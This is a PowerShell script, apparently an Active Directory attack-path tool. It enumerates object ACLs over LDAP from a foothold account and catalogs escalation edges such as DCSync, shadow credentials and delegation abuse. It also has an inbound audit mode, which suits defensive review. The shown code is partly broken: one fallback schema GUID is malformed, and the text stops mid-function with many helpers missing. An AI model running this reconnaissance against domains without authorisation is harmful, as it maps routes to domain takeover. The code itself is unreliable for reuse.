#Requires -Version 5.1
<#
.SYNOPSIS
    Find Active Directory privilege-escalation paths from a foothold, over LDAP only.

.DESCRIPTION
    Find-DangerousACLs answers the question you have right after landing as a plain
    domain user: what can I escalate through from here?

    Starting from a foothold (you, by default) it expands your group SIDs, reads the
    security descriptor of every user, computer, group, gMSA, OU, GPO and container in
    the domain, decodes each access-control entry down to its attribute or extended
    right, and reports:
      - every escalation edge your SIDs hold (Outbound mode, the default)
      - the shortest path those edges open to Domain Admins and other goals
      - the command that uses each edge, in your toolset

    Inbound mode (-Targets) answers the opposite question: who can do what to these
    objects? It replaces the v1 behaviour (-TargetGroup "Domain Admins").

    The tool talks LDAP to one domain controller and nothing else: no SMB, no RPC,
    no port scans, no SYSVOL. It never writes to Active Directory. It loads only
    framework assemblies that ship with Windows.

    What it does not hide: it is a .ps1, so AMSI and script-block logging see it like
    any other script, and wldap32.dll is loaded into the host process as by any AD
    query.

.PARAMETER As
    The foothold: DOM\name, user@domain, a bare sAMAccountName, a SID or a DN.
    Default: the current identity. Outbound mode only.

.PARAMETER Targets
    Objects to analyse in Inbound mode: who can do what to them. Same identity forms
    as -As. Alias: TargetGroup (v1 compatibility).

.PARAMETER Goals
    Overrides the path-search goal set. Default: Domain Admins, Enterprise Admins,
    Administrator, krbtgt, the domain object and every domain controller.

.PARAMETER SearchBase
    DN of the subtree to scan. Default: the domain naming context.

.PARAMETER Server
    Domain controller to query. Default: -Server, then $env:LOGONSERVER, then the
    domain locator. If none can be found, the tool asks you for -Server.

.PARAMETER Domain
    DNS name of the domain. Default: the computer's domain.

.PARAMETER Credential
    Credentials for the LDAP bind. Default: the current logon session.

.PARAMETER Ldaps
    Connect on 636 instead of 389.

.PARAMETER SkipCertificateCheck
    Accept any LDAPS certificate. Only valid with -Ldaps.

.PARAMETER NoSeal
    Do not request LDAP signing and sealing. They are on by default.

.PARAMETER NoPaths
    Skip the path search. Outbound mode only.

.PARAMETER MaxDepth
    Maximum number of hops per path. Default 10. Outbound mode only.

.PARAMETER Delay
    Milliseconds to pause between paged search requests. Default 0.

.PARAMETER Toolkit
    Which abuse commands to print: Native, PowerView, Impacket or All. Default Native.

.PARAMETER ShowAll
    Also list the non-escalation ACEs ("Other ACEs"). Nothing is ever deleted from
    the analysis; this switch only decides what is printed.

.PARAMETER OutFile
    Export the result. The extension picks the format: .json, .csv or .md.

.PARAMETER NoColor
    Plain output. Automatic when output is redirected.

.PARAMETER ListEdges
    Print the catalog of edges the tool detects and exit. No LDAP.

.PARAMETER ExportCsv
    v1 compatibility. Same as -OutFile with a .csv path.

.PARAMETER UseNativeMethods
    v1 compatibility. Accepted and ignored: everything is native now.

.PARAMETER ExcludeExpectedAccounts
    v1 compatibility. Accepted and ignored: edge rules replaced the account filter,
    and nothing real is ever dropped.

.PARAMETER Obfuscate
    v1 compatibility. Accepted and ignored: this version has no obfuscation or
    logging-evasion features.

.EXAMPLE
    PS> .\Find-DangerousACLs.ps1
    Outbound audit as the current user, with paths and Native abuse commands.

.EXAMPLE
    PS> .\Find-DangerousACLs.ps1 -As 'CORP\jsmith' -Toolkit Impacket -OutFile .\jsmith.json
    Outbound audit from jsmith's point of view, Impacket commands, JSON export.

.EXAMPLE
    PS> .\Find-DangerousACLs.ps1 -Targets 'Domain Admins' -ExportCsv .\da.csv
    Inbound audit of one group: who can do what to Domain Admins (the v1 usage).

.EXAMPLE
    PS> .\Find-DangerousACLs.ps1 -Server dc01.corp.local -Domain corp.local -Credential (Get-Credential) -As jsmith
    From a host that is not domain-joined.

.EXAMPLE
    PS> .\Find-DangerousACLs.ps1 -ListEdges
    Print the edge catalog. No LDAP.

.NOTES
    Version 2.0.0. Requires Windows PowerShell 5.1 and line of sight to a domain
    controller (389 or 636). Reads one domain per run; principals from other domains
    appear as foreign SIDs.
#>
[CmdletBinding(DefaultParameterSetName = 'Outbound')]
param(
    [Parameter(ParameterSetName = 'Outbound', Position = 0)]
    [string]$As,

    [Parameter(ParameterSetName = 'Outbound')]
    [string[]]$Goals,

    [Parameter(ParameterSetName = 'Outbound')]
    [ValidateRange(1, 100)]
    [int]$MaxDepth = 10,

    [Parameter(ParameterSetName = 'Outbound')]
    [switch]$NoPaths,

    [Parameter(Mandatory = $true, ParameterSetName = 'Inbound', Position = 0)]
    [Alias('TargetGroup')]
    [string[]]$Targets,

    [Parameter(ParameterSetName = 'Catalog')]
    [switch]$ListEdges,

    [string]$SearchBase,
    [string]$Server,
    [string]$Domain,
    [pscredential]$Credential,
    [switch]$Ldaps,
    [switch]$SkipCertificateCheck,
    [switch]$NoSeal,
    [ValidateRange(0, 60000)]
    [int]$Delay = 0,
    [ValidateSet('Native', 'PowerView', 'Impacket', 'All')]
    [string]$Toolkit = 'Native',
    [switch]$ShowAll,
    [string]$OutFile,
    [switch]$NoColor,
    [string]$ExportCsv,
    [switch]$UseNativeMethods,
    [switch]$ExcludeExpectedAccounts,
    [switch]$Obfuscate
)

function Find-DangerousACLs {
    <#
    .SYNOPSIS
        Find Active Directory privilege-escalation paths from a foothold, over LDAP only.
    .DESCRIPTION
        Outbound mode (default): what can the foothold escalate through? Inbound mode
        (-Targets): who can do what to these objects? Catalog mode (-ListEdges): print
        the edge catalog. Full help: Get-Help .\Find-DangerousACLs.ps1 -Full
    #>
    [CmdletBinding(DefaultParameterSetName = 'Outbound')]
    param(
        [Parameter(ParameterSetName = 'Outbound', Position = 0)]
        [string]$As,

        [Parameter(ParameterSetName = 'Outbound')]
        [string[]]$Goals,

        [Parameter(ParameterSetName = 'Outbound')]
        [ValidateRange(1, 100)]
        [int]$MaxDepth = 10,

        [Parameter(ParameterSetName = 'Outbound')]
        [switch]$NoPaths,

        [Parameter(Mandatory = $true, ParameterSetName = 'Inbound', Position = 0)]
        [Alias('TargetGroup')]
        [string[]]$Targets,

        [Parameter(ParameterSetName = 'Catalog')]
        [switch]$ListEdges,

        [string]$SearchBase,
        [string]$Server,
        [string]$Domain,
        [pscredential]$Credential,
        [switch]$Ldaps,
        [switch]$SkipCertificateCheck,
        [switch]$NoSeal,
        [ValidateRange(0, 60000)]
        [int]$Delay = 0,
        [ValidateSet('Native', 'PowerView', 'Impacket', 'All')]
        [string]$Toolkit = 'Native',
        [switch]$ShowAll,
        [string]$OutFile,
        [switch]$NoColor,
        [string]$ExportCsv,
        [switch]$UseNativeMethods,
        [switch]$ExcludeExpectedAccounts,
        [switch]$Obfuscate
    )

    $options = ConvertTo-FdaOptions -BoundParameters $PSBoundParameters
    foreach ($notice in $options.LegacyNotices) { Write-FdaNotice -Message $notice }
    if ($SkipCertificateCheck -and -not $Ldaps) {
        throw '-SkipCertificateCheck is only valid together with -Ldaps.'
    }

    if ($options.Mode -eq 'Catalog') {
        Get-FdaEdgeCatalog | Format-Table -Property Edge, Targets, BaseSeverity, Description -AutoSize -Wrap | Out-Host
        return
    }

    $version = Get-FdaVersion
    $startedAt = Get-Date
    $timer = [System.Diagnostics.Stopwatch]::StartNew()
    $connection = $null
    $result = $null

    try {
        # 1. Connect and read rootDSE.
        $dcName = Resolve-FdaServer -Server $Server -Domain $Domain
        $connection = Connect-FdaLdap -Server $dcName -Credential $Credential -Domain $Domain -Ldaps:$Ldaps -SkipCertificateCheck:$SkipCertificateCheck -NoSeal:$NoSeal
        $transport = 'LDAP 389'
        if ($Ldaps) { $transport = 'LDAPS 636' }
        if (-not $NoSeal) { $transport = $transport + ', signed and sealed' }

        $rootDse = Get-FdaRootDse -Connection $connection
        $domainDn = [string]$rootDse['defaultNamingContext']
        $configNc = [string]$rootDse['configurationNamingContext']
        $schemaNc = [string]$rootDse['schemaNamingContext']
        if (-not $domainDn) { throw 'The domain controller did not return defaultNamingContext.' }

        $domainDns = $Domain
        if (-not $domainDns) {
            $labels = @($domainDn -split ',' | Where-Object { $_ -like 'DC=*' } | ForEach-Object { $_.Substring(3) })
            $domainDns = ($labels -join '.')
        }
        $base = $SearchBase
        if (-not $base) { $base = $domainDn }

        $domainSid = $null
        $machineAccountQuota = $null
        $domainRows = @(Search-FdaLdap -Connection $connection -BaseDn $domainDn -Filter '(objectClass=domainDNS)' -Scope Base -Attributes @('objectSid', 'ms-DS-MachineAccountQuota'))
        if ($domainRows.Count -gt 0) {
            $domainSid = Get-FdaSidValue -Bytes (Get-FdaAttributeValue -DirectoryObject $domainRows[0] -Name 'objectSid')
            $quotaValue = Get-FdaAttributeValue -DirectoryObject $domainRows[0] -Name 'ms-DS-MachineAccountQuota'
            if ($null -ne $quotaValue) { $machineAccountQuota = [int]$quotaValue }
        }

        $netbios = $null
        try {
            $netbios = Get-FdaNetbiosName -Connection $connection -ConfigurationNc $configNc -DomainDn $domainDn
        } catch {
            $netbios = $null
        }
        if (-not $netbios) { $netbios = (($domainDns -split '\.')[0]).ToUpperInvariant() }

        # 3. Schema GUIDs.
        $schema = Get-FdaFallbackSchema
        if ($schemaNc -and $configNc) {
            try {
                $schema = Resolve-FdaSchema -Connection $connection -SchemaNc $schemaNc -ConfigurationNc $configNc
            } catch {
                Write-FdaNotice -Message ('Schema lookup failed ({0}). Using the built-in GUID table; Windows LAPS attributes may be missing.' -f $_.Exception.Message)
            }
        }

        $sidIndex = @{}
        $edges = New-Object System.Collections.Generic.List[object]
        $other = New-Object System.Collections.Generic.List[object]
        $paths = New-Object System.Collections.Generic.List[object]
        $goalSids = New-Object System.Collections.Generic.List[string]
        $scanned = 0
        $pages = 0
        $deny = 0
        $foothold = $null
        $mode = $options.Mode

        if ($mode -eq 'Outbound') {
            # 2. The foothold and its SIDs.
            $foothold = Get-FdaFoothold -Connection $connection -DefaultNc $domainDn -DomainDns $domainDns -DomainNetbios $netbios -DomainSid $domainSid -As $As
            Write-Verbose -Message ('Foothold {0} ({1}) holds {2} SIDs.' -f $foothold.Name, $foothold.Sid, $foothold.Sids.Count)

            # 4-5. Scan and index.
            $scan = Invoke-FdaAclScan -Connection $connection -SearchBase $base -DelayMs $Delay
            foreach ($n in $scan.Nodes) { if ($n.Sid) { $sidIndex[$n.Sid] = $n } }
            $scanned = $scan.Nodes.Count
            $pages = $scan.Pages

            $index = New-FdaEdgeIndex -Nodes $scan.Nodes -Descriptors $scan.Descriptors -Schema $schema -DomainSid $domainSid
            $deny = $index.DenyAcesSkipped

            $held = @{}
            foreach ($s in $foothold.Sids) { $held[$s] = $true }
            foreach ($e in $index.Edges) { if ($held.ContainsKey($e.TrusteeSid)) { $edges.Add($e) } }
            foreach ($o in $index.Other) { if ($held.ContainsKey($o.TrusteeSid)) { $other.Add($o) } }

            # 6. Goals.
            if ($Goals) {
                foreach ($g in $Goals) {
                    $goalObject = Resolve-FdaPrincipal -Connection $connection -DefaultNc $domainDn -Identity $g -DomainDns $domainDns -DomainNetbios $netbios -DomainSid $domainSid
                    if ($null -eq $goalObject) {
                        Write-FdaNotice -Message ('Goal ''{0}'' was not found; skipping.' -f $g)
                        continue
                    }
                    $goalNode = ConvertTo-FdaNode -DirectoryObject $goalObject
                    if ($goalNode.Sid) {
                        $goalSids.Add($goalNode.Sid)
                        if (-not $sidIndex.ContainsKey($goalNode.Sid)) { $sidIndex[$goalNode.Sid] = $goalNode }
                    }
                }
            } else {
                foreach ($g in (Get-FdaDefaultGoals -DomainSid $domainSid -Nodes $scan.Nodes)) { $goalSids.Add($g) }
            }

            $null = Resolve-FdaSidNames -Connection $connection -DefaultNc $domainDn -Sids $foothold.Sids -SidIndex $sidIndex

            # Paths.
            if (-not $NoPaths) {
                $resolver = New-FdaResolver -Connection $connection -DefaultNc $domainDn
                $foundPaths = @(Find-FdaPrivilegePaths -EdgeIndex $index.EdgeIndex -StartSids $foothold.Sids -GoalSids $goalSids.ToArray() -ResolvePrincipal $resolver.Resolve -MaxDepth $MaxDepth)
                foreach ($p in $foundPaths) { $paths.Add($p) }
                foreach ($k in @($resolver.Nodes.Keys)) { if (-not $sidIndex.ContainsKey($k)) { $sidIndex[$k] = $resolver.Nodes[$k] } }
            }
        }
        else {
            # Inbound: every trustee on the target objects.
            $targetObjects = New-Object System.Collections.Generic.List[object]
            foreach ($t in $Targets) {
                $targetObject = Resolve-FdaPrincipal -Connection $connection -DefaultNc $domainDn -Identity $t -DomainDns $domainDns -DomainNetbios $netbios -DomainSid $domainSid -Attributes (Get-FdaScanAttributes)
                if ($null -eq $targetObject) {
                    Write-FdaNotice -Message ('Target ''{0}'' was not found; skipping.' -f $t)
                    continue
                }
                $targetObjects.Add($targetObject)
            }
            if ($targetObjects.Count -eq 0) { throw 'None of the -Targets objects were found in the domain.' }

            $scan = ConvertTo-FdaScanResult -DirectoryObjects $targetObjects.ToArray()
            foreach ($n in $scan.Nodes) { if ($n.Sid) { $sidIndex[$n.Sid] = $n } }
            $scanned = $scan.Nodes.Count

            $index = New-FdaEdgeIndex -Nodes $scan.Nodes -Descriptors $scan.Descriptors -Schema $schema -DomainSid $domainSid
            $deny = $index.DenyAcesSkipped
            foreach ($e in $index.Edges) { $edges.Add($e) }
            foreach ($o in $index.Other) { $other.Add($o) }

            $wanted = New-Object System.Collections.Generic.List[string]
            foreach ($e in $edges) { $wanted.Add($e.TrusteeSid) }
            foreach ($o in $other) { $wanted.Add($o.TrusteeSid) }
            $null = Resolve-FdaSidNames -Connection $connection -DefaultNc $domainDn -Sids $wanted.ToArray() -SidIndex $sidIndex
        }

        # 7. Result.
        $timer.Stop()
        $summary = @{ Critical = 0; High = 0; Medium = 0; Low = 0; PathsFound = $paths.Count }
        foreach ($e in $edges) { $summary[$e.Severity] = ($summary[$e.Severity] + 1) }
        $footholdInfo = $null
        if ($null -ne $foothold) {
            $footholdInfo = @{ Name = $foothold.Name; Sid = $foothold.Sid; Sids = @($foothold.Sids) }
        }
        $targetNames = @()
        if ($mode -eq 'Inbound') { $targetNames = @($Targets) }

        $result = [pscustomobject]@{
            Version              = $version
            Mode                 = $mode
            Domain               = $domainDns
            DomainDn             = $domainDn
            Server               = $dcName
            Transport            = $transport
            Foothold             = $footholdInfo
            Targets              = $targetNames
            Goals                = @($goalSids.ToArray())
            SearchBase           = $base
            StartedAt            = $startedAt.ToString('yyyy-MM-dd HH:mm:ss')
            DurationMs           = [int]$timer.ElapsedMilliseconds
            ObjectsScanned       = $scanned
            Pages                = $pages
            MachineAccountQuota  = $machineAccountQuota
            Edges                = @($edges.ToArray())
            Paths                = @($paths.ToArray())
            Other                = @($other.ToArray())
            DenyAcesSkipped      = $deny
            Summary              = $summary
            SidIndex             = $sidIndex
            DomainNetbios        = $netbios
            DomainSid            = $domainSid
            Schema               = $schema
        }
    }
    finally {
        if ($null -ne $connection) { $connection.Dispose() }
    }

    # 7. Render and export.
    $report = Format-FdaReport -Result $result -Toolkit $Toolkit -ShowAll:$ShowAll
    Write-FdaReport -Report $report -NoColor:$NoColor
    if ($options.OutFile) {
        Export-FdaResult -Result $result -Path $options.OutFile
        Write-Host ('Exported to {0}' -f $options.OutFile)
    }
    return $result
}

# =====================================================================
# Region 1: constants and catalog
# =====================================================================

function Get-FdaVersion {
    [CmdletBinding()]
    param()
    return '2.0.0'
}

function Get-FdaEdgeCatalog {
    <#
    .SYNOPSIS
        The escalation edges this tool detects, in display order.
    #>
    [CmdletBinding()]
    param()
    $rows = @(
        @{ Edge = 'GenericAll';                     Targets = 'any';                         Description = 'Full control of the object.';                                              BaseSeverity = 'High' }
        @{ Edge = 'WriteDacl';                      Targets = 'any';                         Description = 'Can rewrite the object''s permissions (grant yourself anything).';       BaseSeverity = 'High' }
        @{ Edge = 'WriteOwner';                     Targets = 'any';                         Description = 'Can take ownership, then rewrite permissions.';                        BaseSeverity = 'Medium' }
        @{ Edge = 'Owns';                           Targets = 'any';                         Description = 'Owns the object; an owner can always rewrite permissions.';            BaseSeverity = 'Medium' }
        @{ Edge = 'GenericWrite';                   Targets = 'user, computer, group, gMSA';  Description = 'Can write any attribute.';                                             BaseSeverity = 'Medium' }
        @{ Edge = 'AddMember';                      Targets = 'group';                       Description = 'Can add or remove members of the group.';                              BaseSeverity = 'High' }
        @{ Edge = 'ForceChangePassword';            Targets = 'user';                        Description = 'Can reset the user''s password.';                                       BaseSeverity = 'High' }
        @{ Edge = 'WriteSPN';                       Targets = 'user';                        Description = 'Can set an SPN on the user: targeted Kerberoasting.';                   BaseSeverity = 'Low' }
        @{ Edge = 'AddKeyCredential';               Targets = 'user, computer';              Description = 'Can add a key credential and authenticate as the account (shadow credentials).'; BaseSeverity = 'High' }
        @{ Edge = 'AddAllowedToAct';                Targets = 'computer';                    Description = 'Can configure resource-based constrained delegation on the computer.';   BaseSeverity = 'High' }
        @{ Edge = 'DCSync';                         Targets = 'domain';                      Description = 'Can replicate directory changes: dump any credential in the domain.';   BaseSeverity = 'Critical' }
        @{ Edge = 'DS-Replication-Get-Changes';     Targets = 'domain';                      Description = 'Half of DCSync; needs Get-Changes-All too.';                           BaseSeverity = 'High' }
        @{ Edge = 'DS-Replication-Get-Changes-All'; Targets = 'domain';                      Description = 'Half of DCSync; needs Get-Changes too.';                               BaseSeverity = 'High' }
        @{ Edge = 'ReadLAPSPassword';               Targets = 'computer';                    Description = 'Can read the computer''s LAPS-managed local administrator password.';    BaseSeverity = 'Medium' }
        @{ Edge = 'ReadGMSAPassword';               Targets = 'gMSA';                        Description = 'Can read the gMSA''s managed password.';                                 BaseSeverity = 'High' }
        @{ Edge = 'WriteGPLink';                    Targets = 'ou, domain';                  Description = 'Can link a GPO to the OU or domain: code execution where it applies.';  BaseSeverity = 'High' }
        @{ Edge = 'WriteGPCFileSysPath';            Targets = 'gpo';                         Description = 'Can repoint the GPO folder: code execution where it applies.';          BaseSeverity = 'High' }
    )
    foreach ($row in $rows) { [pscustomobject]$row }
}

function Write-FdaNotice {
    <#
    .SYNOPSIS
        Writes one warning line. The only place warnings are emitted.
    #>
    [CmdletBinding()]
    param([Parameter(Mandatory = $true)][string]$Message)
    Write-Warning -Message $Message
}

# =====================================================================
# Region 2: SID and text utilities
# =====================================================================

function Get-FdaFallbackSchema {
    <#
    .SYNOPSIS
        The built-in GUID table, used when the schema lookup fails or is silent.
    #>
    [CmdletBinding()]
    param()
    return @{
        Attribute = @{
            'member'                                      = [guid]'bf9679c0-0de6-11d0-a285-00aa003049e2'
            'servicePrincipalName'                        = [guid]'f3a64788-5306-11d1-a9c5-0000f80367c1'
            'gPLink'                                      = [guid]'f30e3bbe-9ff0-11d1-b603-0000f80367c1'
            'gPCFileSysPath'                              = [guid]'f30e3bbf-9ff0-11d1-b603-0000f80367c1'
            'msDS-KeyCredentialLink'                      = [guid]'5b47d60f-6099-472a-8011-150db4b4552'
            'msDS-AllowedToActOnBehalfOfOtherIdentity'    = [guid]'3f78c3e5-f79a-46bd-a0b8-9d18116ddc79'
            'ms-Mcs-AdmPwd'                               = [guid]'d02dad3d-6bd9-4641-a7ae-6166bb736f35'
            'adminDescription'                            = [guid]'bf967a80-0de6-11d0-a285-00aa003049e2'
        }
        Right = @{
            'User-Force-Change-Password'                  = [guid]'00299570-246d-11d0-a768-00aa006e0529'
            'DS-Replication-Get-Changes'                  = [guid]'1131f6aa-9c07-11d1-f79f-00c04fc2dcd2'
            'DS-Replication-Get-Changes-All'              = [guid]'1131f6ad-9c07-11d1-f79f-00c04fc2dcd2'
            'ms-LAPS-Encrypted-Password-Attributes'       = [guid]'f3531ec6-6330-4f8e-8d39-7a671fbac605'
        }
        Source = 'fallback'
    }
}

function Get-FdaGuidName {
    <#
    .SYNOPSIS
        Resolves a GUID back to its attribute or extended-right name, or $null.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][hashtable]$Schema,
        [AllowNull()][guid]$Guid
    )
    if ($null -eq $Guid -or $Guid -eq [guid]::Empty) { return $null }
    foreach ($key in @($Schema.Attribute.Keys)) { if ($Schema.Attribute[$key] -eq $Guid) { return [string]$key } }
    foreach ($key in @($Schema.Right.Keys)) { if ($Schema.Right[$key] -eq $Guid) { return [string]$key } }
    return $null
}

function Get-FdaLapsGuids {
    <#
    .SYNOPSIS
        The LAPS GUID set in a fixed order, limited to what the schema has.
    #>
    [CmdletBinding()]
    param([Parameter(Mandatory = $true)][hashtable]$Schema)
    $result = New-Object System.Collections.Generic.List[guid]
    $attributeNames = @('ms-Mcs-AdmPwd', 'msLAPS-Password', 'msLAPS-EncryptedPassword', 'msLAPS-EncryptedPasswordHistory', 'msLAPS-EncryptedDSRMPassword')
    foreach ($name in $attributeNames) {
        if ($Schema.Attribute.ContainsKey($name)) { $result.Add($Schema.Attribute[$name]) }
    }
    if ($Schema.Right.ContainsKey('ms-LAPS-Encrypted-Password-Attributes')) { $result.Add($Schema.Right['ms-LAPS-Encrypted-Password-Attributes']) }
    # Emits the GUIDs one by one; callers wrap the call in @().
    return $result.ToArray()
}

function Split-FdaSid {
    <#
    .SYNOPSIS
        Splits a SID string into its domain part and its relative ID.
    #>
    [CmdletBinding()]
    param([Parameter(Mandatory = $true)][string]$Sid)
    $sidObject = [System.Security.Principal.SecurityIdentifier]::new($Sid)
    $bytes = New-Object byte[] $sidObject.BinaryLength
    $sidObject.GetBinaryForm($bytes, 0)
    $rid = [System.BitConverter]::ToUInt32($bytes, $bytes.Length - 4)
    return [pscustomobject]@{ DomainSid = $sidObject.AccountDomainSid.Value; Rid = $rid }
}

function Get-FdaSidValue {
    <#
    .SYNOPSIS
        Converts objectSid bytes to a SID string, or $null.
    #>
    [CmdletBinding()]
    param([AllowNull()][object]$Bytes)
    if ($null -eq $Bytes) { return $null }
    if ($Bytes -isnot [byte[]]) { return [string]$Bytes }
    try {
        return [System.Security.Principal.SecurityIdentifier]::new($Bytes, 0).Value
    }
    catch {
        return $null
    }
}

function Get-FdaWellKnownSidName {
    <#
    .SYNOPSIS
        Name for a universal, built-in or (when -DomainSid matches) well-known domain SID. Else $null.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][string]$Sid,
        [string]$DomainSid
    )
    $universal = @{
        'S-1-1-0'   = 'Everyone'
        'S-1-3-0'   = 'Creator Owner'
        'S-1-3-1'   = 'Creator Group'
        'S-1-5-7'   = 'NT AUTHORITY\Anonymous Logon'
        'S-1-5-9'   = 'NT AUTHORITY\Enterprise Domain Controllers'
        'S-1-5-10'  = 'NT AUTHORITY\SELF'
        'S-1-5-11'  = 'NT AUTHORITY\Authenticated Users'
        'S-1-5-12'  = 'NT AUTHORITY\Restricted Code'
        'S-1-5-13'  = 'NT AUTHORITY\Terminal Server Users'
        'S-1-5-18'  = 'NT AUTHORITY\SYSTEM'
        'S-1-5-19'  = 'NT AUTHORITY\LOCAL SERVICE'
        'S-1-5-20'  = 'NT AUTHORITY\NETWORK SERVICE'
    }
    if ($universal.ContainsKey($Sid)) { return $universal[$Sid] }

    if ($Sid.StartsWith('S-1-5-32-')) {
        $builtin = @{
            '544' = 'Administrators'; '545' = 'Users'; '546' = 'Guests'; '547' = 'Power Users'
            '548' = 'Account Operators'; '549' = 'Server Operators'; '550' = 'Print Operators'; '551' = 'Backup Operators'
            '552' = 'Replicator'; '553' = 'RAS Servers'; '554' = 'Pre-Windows 2000 Compatible Access'; '555' = 'Remote Desktop Users'
            '556' = 'Network Configuration Operators'; '557' = 'Incoming Forest Trust Builders'; '558' = 'Performance Monitor Users'
            '559' = 'Performance Log Users'; '560' = 'Windows Authorization Access Group'; '561' = 'Terminal Server License Servers'
            '562' = 'Distributed COM Users'; '568' = 'IIS_IUSRS'; '569' = 'Hyper-V Administrators'
            '570' = 'Access Control Assistance Operators'; '571' = 'Remote Management Users'
        }
        $builtinRid = $Sid.Substring($Sid.LastIndexOf('-') + 1)
        if ($builtin.ContainsKey($builtinRid)) { return ('BUILTIN\' + $builtin[$builtinRid]) }
        return $null
    }

    $parts = $Sid.Split('-')
    if ($parts.Length -eq 8 -and $parts[0] -eq 'S' -and $parts[1] -eq '1' -and $parts[2] -eq '5' -and $parts[3] -eq '21') {
        $domain = ($parts[0..6] -join '-')
        if ($DomainSid -and $domain -eq $DomainSid) {
            $domainRids = @{
                '498' = 'Denied RODC Password Replication Group'; '500' = 'Administrator'; '501' = 'Guest'; '502' = 'krbtgt'
                '512' = 'Domain Admins'; '513' = 'Domain Users'; '514' = 'Domain Guests'; '515' = 'Domain Computers'
                '516' = 'Domain Controllers'; '517' = 'Cert Publishers'; '518' = 'Schema Admins'; '519' = 'Enterprise Admins'
                '520' = 'GPO Creator Owners'; '521' = 'Read-only Domain Controllers'; '522' = 'Cloneable Domain Controllers'
                '525' = 'Protected Users'; '526' = 'Key Admins'; '527' = 'Enterprise Key Admins'
                '553' = 'RAS and IAS Servers'; '571' = 'Allowed RODC Password Replication Group'
            }
            $ridPart = $parts[7]
            if ($domainRids.ContainsKey($ridPart)) { return $domainRids[$ridPart] }
        }
    }
    return $null
}

function Format-FdaSidName {
    <#
    .SYNOPSIS
        Display name for a SID: NETBIOS\name when indexed, else its well-known name, else the SID.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][string]$Sid,
        [hashtable]$SidIndex,
        [string]$DomainNetbios,
        [string]$DomainSid
    )
    if ($null -ne $SidIndex -and $SidIndex.ContainsKey($Sid)) {
        $entry = $SidIndex[$Sid]
        $name = $null
        if ($entry -is [string]) { $name = $entry } elseif ($null -ne $entry) { $name = $entry.Name }
        if ($name) {
            if ($name -match '^S-1-') { return ('{0} (foreign principal)' -f $Sid) }
            if ($DomainSid -and $Sid -eq $DomainSid) { return ('{0} (domain object)' -f $name) }
            if ($DomainNetbios) { return ('{0}\{1}' -f $DomainNetbios, $name) }
            return [string]$name
        }
    }
    $wellKnown = Get-FdaWellKnownSidName -Sid $Sid -DomainSid $DomainSid
    if ($wellKnown) { return $wellKnown }
    return ('{0} (unresolved)' -f $Sid)
}

# =====================================================================
# Region 3: ACE decoding
# =====================================================================

function ConvertTo-FdaAce {
    <#
    .SYNOPSIS
        Turns an nTSecurityDescriptor blob into an owner SID and a list of ace records.
    #>
    [CmdletBinding()]
    param([Parameter(Mandatory = $true)][AllowNull()][AllowEmptyCollection()][byte[]]$SecurityDescriptor)

    $aces = New-Object System.Collections.Generic.List[object]
    $ownerSid = $null
    if ($null -eq $SecurityDescriptor -or $SecurityDescriptor.Length -eq 0) {
        return [pscustomobject]@{ OwnerSid = $null; Aces = @() }
    }

    $descriptor = [System.Security.AccessControl.RawSecurityDescriptor]::new($SecurityDescriptor, 0)
    if ($null -ne $descriptor.Owner) { $ownerSid = $descriptor.Owner.Value }
    $dacl = $descriptor.DiscretionaryAcl
    if ($null -eq $dacl) { return [pscustomobject]@{ OwnerSid = $ownerSid; Aces = @() } }

    $allowTypes = @('AccessAllowed', 'AccessAllowedObject', 'AccessAllowedCallback', 'AccessAllowedCallbackObject')
    $denyTypes = @('AccessDenied', 'AccessDeniedObject', 'AccessDeniedCallback', 'AccessDeniedCallbackObject')
    $flagInherited = [int][System.Security.AccessControl.AceFlags]::Inherited
    $flagInheritOnly = [int][System.Security.AccessControl.AceFlags]::InheritOnly
    $flagObjectTypePresent = [int][System.Security.AccessControl.ObjectAceFlags]::ObjectAceTypePresent
    $flagInheritedTypePresent = [int][System.Security.AccessControl.ObjectAceFlags]::InheritedObjectAceTypePresent

    foreach ($ace in $dacl) {
        $qualified = $ace -as [System.Security.AccessControl.QualifiedAce]
        if ($null -eq $qualified) { continue }
        $aceTypeName = $ace.AceType.ToString()
        $qualifier = $null
        if ($allowTypes -contains $aceTypeName) { $qualifier = 'Allow' }
        elseif ($denyTypes -contains $aceTypeName) { $qualifier = 'Deny' }
        else { continue }

        $isObjectAce = ($ace -is [System.Security.AccessControl.ObjectAce])
        $objectType = [guid]::Empty
        $inheritedObjectType = [guid]::Empty
        if ($isObjectAce) {
            if ((([int]$ace.ObjectAceFlags) -band $flagObjectTypePresent) -ne 0) { $objectType = $ace.ObjectAceType }
            if ((([int]$ace.ObjectAceFlags) -band $flagInheritedTypePresent) -ne 0) { $inheritedObjectType = $ace.InheritedObjectAceType }
        }
        $flags = [int]$ace.AceFlags

        $aces.Add([pscustomobject]@{
            TrusteeSid           = $qualified.SecurityIdentifier.Value
            Qualifier            = $qualifier
            Mask                 = [int]$qualified.AccessMask
            ObjectType           = $objectType
            InheritedObjectType  = $inheritedObjectType
            IsInherited          = (($flags -band $flagInherited) -ne 0)
            IsInheritOnly        = (($flags -band $flagInheritOnly) -ne 0)
            IsObjectAce          = $isObjectAce
        })
    }
    return [pscustomobject]@{ OwnerSid = $ownerSid; Aces = @($aces.ToArray()) }
}

function Test-FdaMaskHas {
    <#
    .SYNOPSIS
        True when the access mask contains at least one bit of -Right.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][int]$Mask,
        [Parameter(Mandatory = $true)][int]$Right
    )
    return [bool](($Mask -band $Right) -ne 0)
}

function Get-FdaRightName {
    <#
    .SYNOPSIS
        Human-readable access mask, in a fixed bit order, with unknown bits as 0x hex.
    #>
    [CmdletBinding()]
    param([Parameter(Mandatory = $true)][int]$Mask)
    $bits = [ordered]@{
        'GenericAll'     = 0x10000000
        'GenericWrite'   = 0x40000000
        'GenericRead'    = 0x80000000
        'WriteDacl'      = 0x00040000
        'WriteOwner'     = 0x00080000
        'WriteProperty'  = 0x00000020
        'ReadProperty'   = 0x00000010
        'ExtendedRight'  = 0x00000100
        'ListChildren'   = 0x00000004
        'CreateChild'    = 0x00000001
        'DeleteChild'    = 0x00000002
        'Delete'         = 0x00000040
        'DeleteTree'     = 0x00000080
        'Self'           = 0x00000008
        'ReadControl'    = 0x00020000
    }
    $names = New-Object System.Collections.Generic.List[string]
    $known = 0
    foreach ($name in @($bits.Keys)) {
        $bit = [int]$bits[$name]
        $known = ($known -bor $bit)
        if (($Mask -band $bit) -ne 0) { $names.Add($name) }
    }
